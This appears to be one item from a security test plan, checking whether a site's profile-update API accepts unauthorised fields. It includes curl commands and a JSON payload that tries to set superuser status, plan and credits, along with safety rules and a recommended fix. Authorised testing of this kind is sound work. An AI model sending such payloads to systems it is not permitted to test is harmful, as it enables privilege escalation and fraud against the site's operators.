T7 — Mass Assignment on Profile Update

Objective: Test if the profile-update endpoint (PUT /api/api/users.me or similar) blindly applies arbitrary fields from the request body, allowing privilege escalation, plan upgrades, or credit inflation.

Safety rules (salha.md §03):
- Own test account only
- If the vulnerability is confirmed, revert any changes via the UI immediately after the probe
- Do not persist changes beyond the test session

Test steps:

1. GET current profile to establish baseline
   ```bash
   curl -s -H "Authorization: Bearer YOUR_JWT" https://salhakar.com/api/api/users/me | python3 -c "import sys,json; obj=json.loads(sys.stdin.read()); print('Current keys:', list(obj.keys()))"
   ```

2. Send a mass-assignment payload via PUT/PROFILE UPDATE endpoint
   ```bash
   curl -s -X PUT -H "Authorization: Bearer YOUR_JWT" \
        -H "Content-Type: application/json" \
        -d '{"is_superuser": true, "plan_id": 9999, "credits": 999999, "username": "test-user-massassign"}' \
        https://salhakar.com/api/api/users/me
   # Expected status codes: 200, 204, 400, 403

3. Re-fetch profile immediately to check if injected fields persisted
   ```bash
   curl -s -H "Authorization: Bearer YOUR_JWT" https://salhakar.com/api/api/users/me | python3 -c "import sys,json; obj=json.loads(sys.stdin.read()); injected=[k for k in ['is_superuser','plan_id','credits'] if k in obj]; print('Injected fields persisted:', injected); print('After-update relevant:', {k: obj[k] for k in injected})"
   ```

Interpretation:
- **200/204 + fields persisted** → MASS ASSIGNMENT VULNERABLE
  - Attacker can escalate privileges, upgrade plan, or inflate credits
  - [FINDING] T7 — Mass assignment on profile update
  - [Recommended Fix] Implement allow-listed field whitelist; reject unknown fields; use Pydantic/JSON Schema validator with strict=True

- **403** → Server enforces field restrictions (no vulnerability)
  - [OK] T7 — Server rejects mass-assignment fields

- **400** + validation error → Server validates input (no vulnerability)
  - [OK] T7 — Proper input validation in place

- **Other** → Investigate further

Post-test: If fields persisted, revert via UI immediately. Document exact before/after state in your findings.